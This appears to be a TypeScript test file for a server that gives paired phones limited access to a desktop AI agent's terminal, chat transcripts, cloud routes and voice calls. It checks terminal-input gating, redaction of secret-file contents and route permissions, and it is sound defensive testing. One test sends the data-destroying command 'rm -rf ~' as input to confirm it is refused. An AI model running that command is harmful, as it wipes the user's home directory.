      phone.say({ type: 'terminal_input', terminalId: 't-shared', data: 'q' });
      expect(pty.write).toHaveBeenCalledWith('t-shared', 'q');
      expect(typed).toHaveBeenCalledWith('dev-phone-a', 't-shared', 'q');
      open = false;
      pty.write.mockClear();
      phone.say({ type: 'terminal_input', terminalId: 't-shared', data: 'q' });
      expect(pty.write).not.toHaveBeenCalled();
    } finally {
      ws.setPhoneShellRule(null);
      phone.emit('close');
      presence.releaseAllControls('phone-ws4');
    }
  });

  it('a phone types into the agent terminal only while the agent runs, and is told why not', async () => {
    const ws = await import('../server/wsManager.js');
    const presence = await import('../server/presenceManager.js');
    presence.releaseAllControls('ipad-ws');
    presence.releaseAllControls('phone-a');
    const phone = new FakeSocket();
    ws.handleConnection(phone as never, { clientId: 'phone-ws2', label: 'Phone', address: '192.168.1.60', isLocal: false, lineage: 'lp2', deviceId: 'dev-phone-a' });
    phone.say({ type: 'terminal_subscribe', terminalId: 't-shared' });
    pty.fg.set('t-shared', 'zsh');
    phone.say({ type: 'terminal_input', terminalId: 't-shared', data: 'rm -rf ~\r' });
    expect(pty.write).not.toHaveBeenCalled();
    expect(phone.sent.some((m) => m.type === 'terminal_error' && /only while the agent is running/.test(String(m.error)))).toBe(true);
    pty.fg.set('t-shared', 'claude');
    phone.say({ type: 'terminal_input', terminalId: 't-shared', data: 'hello' });
    expect(pty.write).toHaveBeenCalledWith('t-shared', 'hello');
    phone.emit('close');
  });
});

// ── The chat and its edits on a phone (AASC-41 / AASC-44) ────────────────────────────────────────────
// Mounted as server/index.ts mounts them: the phone profile, then the chat router, which redacts for the
// phone the profile marked. HOME points at a temp dir for the transcript (the locator reads only there).
describe('what a phone sees of a secret file in the chat and the edits', () => {
  let chatServer: Server;
  let chatBase = '';
  let chatHome = '';
  let transcript = '';
  const savedHome = process.env.HOME;

  beforeAll(async () => {
    const auth = await import('../server/authManager.js');
    const { createChatRouter } = await import('../server/chat/chatRouter.js');
    const { resetTranscriptLocatorCache } = await import('../server/chat/transcriptLocator.js');
    const { createSubagentTranscriptRouter } = await import('../server/subagentTranscript.js');
    chatHome = realpathSync(mkdtempSync(join(tmpdir(), 'aasc-phone-chat-')));
    process.env.HOME = chatHome;
    resetTranscriptLocatorCache();
    const dir = join(chatHome, '.claude', 'projects', '-proj');
    mkdirSync(dir, { recursive: true });
    transcript = join(dir, 'chat-shared.jsonl');
    const line = (r: unknown) => `${JSON.stringify(r)}\n`;
    writeFileSync(transcript, [
      line({ type: 'assistant', timestamp: '2026-10-16T10:00:00.000Z', message: { role: 'assistant', content: [{ type: 'tool_use', id: 't1', name: 'Read', input: { file_path: '/proj/.env' } }] } }),
      line({ type: 'assistant', timestamp: '2026-10-16T10:00:01.000Z', message: { role: 'assistant', content: [{ type: 'tool_use', id: 'w1', name: 'Write', input: { file_path: '/proj/.env', content: 'API_KEY=sk-123\n' } }] } }),
      line({ type: 'user', timestamp: '2026-10-16T10:00:02.000Z', message: { role: 'user', content: [{ type: 'tool_result', tool_use_id: 'w1', content: 'ok' }] } }),
    ].join(''));
    // A subagent of the session that read the same secret file (AGENTS tab).
    mkdirSync(join(dir, 'chat-shared', 'subagents'), { recursive: true });
    writeFileSync(join(dir, 'chat-shared', 'subagents', 'agent-a1.jsonl'), [
      line({ type: 'user', timestamp: '2026-10-16T10:00:00.000Z', message: { role: 'user', content: 'Check the env file' } }),
      line({ type: 'assistant', timestamp: '2026-10-16T10:00:01.000Z', message: { role: 'assistant', content: [{ type: 'tool_use', id: 's1', name: 'Read', input: { file_path: '/proj/.env' } }] } }),
      line({ type: 'user', timestamp: '2026-10-16T10:00:02.000Z', message: { role: 'user', content: [{ type: 'tool_result', tool_use_id: 's1', content: 'API_KEY=sk-999' }] } }),
      line({ type: 'assistant', timestamp: '2026-10-16T10:00:03.000Z', message: { role: 'assistant', content: [{ type: 'text', text: 'It holds one key.' }] } }),
    ].join(''));
    const session = {
      sessionId: 'chat-shared', cliSource: 'claude', projectPath: '/proj', transcriptPath: transcript, remoteVisible: true,
      subagents: [{ agentId: 'a1' }],
    };
    const app = express();
    app.use('/api', createPhoneProfile({
      phoneOf: (req) => auth.getTokenDeviceId(auth.extractToken(req)),
      sharedProjectPaths: () => [],
      knownProjectPaths: () => [],
      isOpsTerminal: () => false,
      isSharedSession: () => true,
      sessionOfTerminal: () => null,
      terminalOfSession: () => null,
      foregroundProcess: () => null,
      home: home || tmpdir(),
    }), createChatRouter({ getSession: (id) => (id === 'chat-shared' ? session as never : null), isLocal: () => false }),
    createSubagentTranscriptRouter({ getSession: (id) => (id === 'chat-shared' ? session as never : null) }));
    chatServer = createServer(app);
    await new Promise<void>((r) => chatServer.listen(0, '127.0.0.1', r));
    const addr = chatServer.address();
    if (addr && typeof addr === 'object') chatBase = `http://127.0.0.1:${addr.port}`;
  });

  afterAll(async () => {
    await new Promise<void>((r) => chatServer.close(() => r()));
    if (savedHome === undefined) delete process.env.HOME;
    else process.env.HOME = savedHome;
    rmSync(chatHome, { recursive: true, force: true });
  });

  async function get(path: string, phone: boolean) {
    const auth = await import('../server/authManager.js');
    const headers: Record<string, string> = phone
      ? { 'X-Forwarded-For': '192.168.1.80', Authorization: `Bearer ${auth.createToken('dev-phone-chat')}` }
      : { 'X-Forwarded-For': '192.168.1.81', Authorization: `Bearer ${auth.createToken()}` };
    const res = await fetch(`${chatBase}/api${path}`, { headers });
    return await res.json() as { data: Record<string, unknown> };
  }

  it('hides a secret file’s content from a paired phone, even a result read after its call', async () => {
    const first = await get('/sessions/chat-shared/chat', true);
    expect(JSON.stringify(first)).not.toContain('sk-123');
    // The Read's result lands later, in its own after= read.
    appendFileSync(transcript, `${JSON.stringify({ type: 'user', timestamp: '2026-10-16T10:00:03.000Z', message: { role: 'user', content: [{ type: 'tool_result', tool_use_id: 't1', content: 'API_KEY=sk-123' }] } })}\n`);
    const next = await get(`/sessions/chat-shared/chat?after=${encodeURIComponent(first.data.after as string)}`, true);
    const entries = next.data.entries as Array<Record<string, unknown>>;
    expect(entries).toMatchObject([{ kind: 'tool_result', toolUseId: 't1', output: '[Hidden on phones: this touched a secret file]' }]);
    expect(JSON.stringify(next)).not.toContain('sk-123');
  });

  it('shows it to a password sign-in', async () => {
    expect(JSON.stringify(await get('/sessions/chat-shared/chat', false))).toContain('sk-123');
  });

  it('hides what a subagent read from a secret file from a paired phone (AGENTS tab)', async () => {
    const phone = await get('/sessions/chat-shared/subagents/a1/transcript', true);
    expect(JSON.stringify(phone)).not.toContain('sk-999');
    const entries = phone.data.entries as Array<Record<string, unknown>>;
    expect(entries.find((e) => e.role === 'tool_result')).toMatchObject({ output: '[Hidden on phones: this touched a secret file]' });
    expect(entries.find((e) => e.role === 'assistant')).toMatchObject({ text: 'It holds one key.' });
    expect(JSON.stringify(await get('/sessions/chat-shared/subagents/a1/transcript', false))).toContain('sk-999');
  });

  it('marks a secret file in the edits list for a phone, and gives it no hunks', async () => {
    const phone = await get('/sessions/chat-shared/changes', true);
    expect((phone.data.files as Array<Record<string, unknown>>)[0]).toMatchObject({ path: '.env', redacted: true });
    const one = await get('/sessions/chat-shared/changes/0', true);
    expect(one.data).toMatchObject({ hunks: [], redacted: true });
    expect(JSON.stringify(one)).not.toContain('sk-123');
  });
});

// ── AASC Cloud (AASC-51) ─────────────────────────────────────────────────────────────────────────────────

/** Every route the desktop's RESOURCES → Cloud screens call (server/cloud/*Router.ts), relative to /api. */
const DESKTOP_CLOUD_ROUTES: Array<[string, string]> = [
  ['GET', '/resources/cloud/status'], ['POST', '/resources/cloud/connect'], ['POST', '/resources/cloud/recheck'],
  ['POST', '/resources/cloud/disconnect'], ['POST', '/resources/cloud/revoke'],
  ['GET', '/resources/cloud/skill-notes'], ['GET', '/resources/cloud/skill-notes/status'], ['GET', '/resources/cloud/skill-notes/export'],
  ['POST', '/resources/cloud/skill-notes/batch'], ['DELETE', '/resources/cloud/skill-notes/all'],
  ['POST', '/resources/cloud/aliases/device'], ['POST', '/resources/cloud/aliases/status'],
  ['POST', '/resources/cloud/aliases/preview'], ['POST', '/resources/cloud/aliases/reconcile'],
  ['POST', '/resources/cloud/publish-plans'], ['POST', '/resources/cloud/publish-plans/0b6e7a3c-1f2d-4e5a-9b8c-7d6e5f4a3b2c/run'],
  ['POST', '/resources/cloud/install-plans'], ['POST', '/resources/cloud/install-plans/0b6e7a3c-1f2d-4e5a-9b8c-7d6e5f4a3b2c/run'],
  ['POST', '/resources/cloud/downloads'], ['GET', '/resources/cloud/downloads/0b6e7a3c-1f2d-4e5a-9b8c-7d6e5f4a3b2c/file'],
  ['GET', '/resources/cloud/resources'], ['GET', '/resources/cloud/jobs/0b6e7a3c-1f2d-4e5a-9b8c-7d6e5f4a3b2c'],
  ['POST', '/resources/cloud/jobs/0b6e7a3c-1f2d-4e5a-9b8c-7d6e5f4a3b2c/cancel'],
  ['POST', '/resources/cloud/jobs/0b6e7a3c-1f2d-4e5a-9b8c-7d6e5f4a3b2c/retry'],
  ['POST', '/resources/cloud/installs/0b6e7a3c-1f2d-4e5a-9b8c-7d6e5f4a3b2c/restore'],
  ['GET', '/resources/cloud/projects'], ['POST', '/resources/cloud/projects'],
  ['GET', '/resources/cloud/projects/0b6e7a3c-1f2d-4e5a-9b8c-7d6e5f4a3b2c'],
  ['PUT', '/resources/cloud/projects/0b6e7a3c-1f2d-4e5a-9b8c-7d6e5f4a3b2c'],
  ['POST', '/resources/cloud/projects/0b6e7a3c-1f2d-4e5a-9b8c-7d6e5f4a3b2c/associate'],
  ['POST', '/resources/cloud/projects/0b6e7a3c-1f2d-4e5a-9b8c-7d6e5f4a3b2c/get'],
  ['POST', '/resources/cloud/projects/0b6e7a3c-1f2d-4e5a-9b8c-7d6e5f4a3b2c/pull'],
  ['GET', '/resources/cloud/projects/0b6e7a3c-1f2d-4e5a-9b8c-7d6e5f4a3b2c/local'],
  ['POST', '/resources/cloud/projects/jobs/0b6e7a3c-1f2d-4e5a-9b8c-7d6e5f4a3b2c/resources-plan'],
  ['POST', '/resources/cloud/projects/jobs/0b6e7a3c-1f2d-4e5a-9b8c-7d6e5f4a3b2c/retry-resources'],
  // RESOURCES → Projects (AASC-63, Oct 29 2026): this Mac's folders and accounts, ♥/tags, row actions.
  ['GET', '/resources/cloud/projects/github-accounts'], ['GET', '/resources/cloud/projects/candidates'],
  ['GET', '/resources/cloud/projects/folders'], ['GET', '/resources/cloud/projects/meta'],
  ['POST', '/resources/cloud/projects/0b6e7a3c-1f2d-4e5a-9b8c-7d6e5f4a3b2c/meta'],
  ['POST', '/resources/cloud/projects/0b6e7a3c-1f2d-4e5a-9b8c-7d6e5f4a3b2c/remove'],
  ['POST', '/resources/cloud/projects/0b6e7a3c-1f2d-4e5a-9b8c-7d6e5f4a3b2c/check'],
  ['POST', '/resources/cloud/projects/0b6e7a3c-1f2d-4e5a-9b8c-7d6e5f4a3b2c/push'],
  ['PUT', '/resources/cloud/projects/0b6e7a3c-1f2d-4e5a-9b8c-7d6e5f4a3b2c/account'],
  // Remote access (AASC-60): this Mac's Tailscale state, its refresh, and launching the Tailscale app.
  ['GET', '/resources/cloud/remote-access'], ['POST', '/resources/cloud/remote-access/refresh'],
  ['POST', '/resources/cloud/remote-access/open-tailscale'],
];

describe('AASC Cloud from a paired phone (AASC-51)', () => {
  it('the profile opens only the phone’s own read-only cloud routes, never a desktop one, whatever the method', () => {
    for (const [, path] of DESKTOP_CLOUD_ROUTES) {
      for (const method of ['GET', 'POST', 'PUT', 'PATCH', 'DELETE']) expect(phoneRuleFor(method, path), `${method} ${path}`).toBeNull();
    }
    expect(phoneRuleFor('GET', '/phone-cloud/browse')).toBe('allow');
  });

  it('a phone gets 404 for every desktop cloud route under /api/resources/cloud/*, and its own browse works', async () => {
    const auth = await import('../server/authManager.js');
    const { createResourceRouter, resourceErrorHandler } = await import('../server/resourceRouter.js');
    const { createPhoneCloud, createPhoneCloudRouter } = await import('../server/mobile/phoneCloud.js');
    const cloudCalls: string[] = [];
    const cloud = {
      client: {
        async request(method: string, path: string) {
          cloudCalls.push(`${method} ${path}`);
          return { items: [], nextCursor: null };
        },
      },
      status: () => ({
        state: 'connected',
        lastError: null,
        connection: { backendOrigin: 'https://be.example', accountId: 'acct', deviceId: 'mac', deviceName: 'Mac', generation: 1 },
      }),
      onStop: () => () => {},
    } as unknown as import('../server/cloud/types.js').CloudConnector;
    // Mounted too, so the three remote-access routes are refused by the gate and not by their absence (AASC-60).
    const remoteCalls: string[] = [];
    const remoteAccess = {
      view: async () => { remoteCalls.push('view'); return {} as never; },
      refresh: async () => { remoteCalls.push('refresh'); return {} as never; },
      openTailscale: async () => { remoteCalls.push('openTailscale'); return 'opened' as const; },
    };
    const cloudHome = join(tmp, 'cloud-home');
    mkdirSync(cloudHome, { recursive: true });
    const phoneToken = `Bearer ${auth.createToken('dev-phone-cloud')}`;
    // The production order (server/index.ts): RESOURCES with its local gate first, then /api with the profile.
    const app = express();
    app.use(express.json());
    app.use('/api/resources', createResourceRouter({
      sessionProjectPaths: () => [],
      home: cloudHome,
      cloud,
      remoteAccess,
      cloudAliasDirectory: join(cloudHome, 'cloud'),
      // A phone is never this Mac (requestLocality.ts).
      isLocalRequest: () => false,
    }));
    app.use('/api/resources', resourceErrorHandler);
    app.use('/api', createPhoneProfile({
      phoneOf: (req) => auth.getTokenDeviceId(auth.extractToken(req)),
      sharedProjectPaths: () => [],
      knownProjectPaths: () => [],
      isOpsTerminal: () => false,
      foregroundProcess: () => null,
    }), createPhoneCloudRouter(createPhoneCloud({ cloud })));
    app.use('/api', (_req, res) => res.status(404).json({ error: 'Not found' }));
    const cloudServer = createServer(app);
    await new Promise<void>((r) => cloudServer.listen(0, '127.0.0.1', r));
    const addr = cloudServer.address();
    const cloudBase = `http://127.0.0.1:${addr && typeof addr === 'object' ? addr.port : 0}`;
    try {
      for (const [method, path] of DESKTOP_CLOUD_ROUTES) {
        const res = await fetch(`${cloudBase}/api${path}`, {
          method,
          headers: { Authorization: phoneToken, 'Content-Type': 'application/json' },
          body: method === 'GET' ? undefined : '{}',
        });
        expect(res.status, `${method} ${path}`).toBe(404);
      }
      expect(cloudCalls).toEqual([]);
      expect(remoteCalls).toEqual([]);
      const own = await fetch(`${cloudBase}/api/phone-cloud/browse`, { headers: { Authorization: phoneToken } });
      expect(own.status).toBe(200);
      expect(await own.json()).toMatchObject({ connected: true, state: 'connected', resources: [], projects: [] });
    } finally {
      await new Promise<void>((r) => cloudServer.close(() => r()));
      auth.revokeTokensForDevice('dev-phone-cloud');
    }
  });
});

// ── Hold-to-talk dictation (Nov 16 2026) ─────────────────────────────────────────────────────────────────

describe('dictation from a phone', () => {
  it('is open on the dictate route only', () => {
    expect(phoneRuleFor('POST', '/voice/dictate')).toBe('allow');
  });

  it.each([
    ['GET', '/voice/dictate'],
    ['PUT', '/voice/dictate'],
    ['POST', '/voice/dictate/now'],
    ['GET', '/voice/settings'],
    ['PUT', '/voice/settings'],
  ])('stays closed for %s %s', (method, path) => {
    expect(phoneRuleFor(method, path)).toBeNull();
  });
});

// ── The voice call screen's ＋ Add (Nov 24 2026) ─────────────────────────────────────────────────────────

describe('adding to a voice call from a phone', () => {
  it('counts a file against the upload budget and opens the skill pick and take-back routes', () => {
    expect(phoneRuleFor('POST', '/voice/call/call_abc/attach')).toBe('upload');
    expect(phoneRuleFor('POST', '/voice/call/call_abc/skill')).toBe('upload'); // each one tells the paid voice session
    expect(phoneRuleFor('DELETE', '/voice/call/call_abc/attach/att1')).toBe('allow');
    // Jan 2 2027: the call's "Not sent yet" rows; sending them counts as a prompt.
    expect(phoneRuleFor('PUT', '/voice/call/call_abc/rows/row1')).toBe('allow');
    expect(phoneRuleFor('DELETE', '/voice/call/call_abc/rows/row1')).toBe('allow');
    expect(phoneRuleFor('PUT', '/voice/call/call_abc/rows')).toBe('allow');
    expect(phoneRuleFor('POST', '/voice/call/call_abc/rows/send')).toBe('prompt');
  });

  it.each([
    ['GET', '/voice/call/call_abc/attach'],
    ['PUT', '/voice/call/call_abc/attach'],
    ['DELETE', '/voice/call/call_abc/attach'],
  ])('stays closed for %s %s', (method, path) => {
    expect(phoneRuleFor(method, path)).toBeNull();
  });
});

// ── Pausing a voice call (Dec 24 2026) ───────────────────────────────────────────────────────────────────

describe('pausing a voice call from a phone', () => {
  it('opens POST pause, and reading the caller\'s own calls', () => {
    expect(phoneRuleFor('POST', '/voice/call/call_abc/pause')).toBe('allow');
    expect(phoneRuleFor('GET', '/voice/call/call_abc/pause')).toBeNull();
    // The phone's own calls, live and paused; the route lists only the caller's.
    expect(phoneRuleFor('GET', '/voice/active-calls')).toBe('allow');
    expect(phoneRuleFor('POST', '/voice/active-calls')).toBeNull();
  });
});

// ── Saved calls for review (Dec 15 2026): the phone's Info → Calls ──────────────────────────────────────

describe('saved calls from a phone', () => {
  it.each([
    ['GET', '/voice/calls'],
    ['GET', '/voice/calls/call_abc'],
    ['POST', '/voice/calls/call_abc/reviewed'],
    ['DELETE', '/voice/calls/call_abc'],
  ])('allows %s %s (the router itself shows a phone only its own calls)', (method, path) => {
    expect(phoneRuleFor(method, path)).toBe('allow');
  });

  it.each([
    ['POST', '/voice/calls'],
    ['PUT', '/voice/calls/call_abc'],
    ['GET', '/voice/calls/call_abc/reviewed'],
    ['DELETE', '/voice/calls'],
  ])('stays closed for %s %s', (method, path) => {
    expect(phoneRuleFor(method, path)).toBeNull();
  });
});
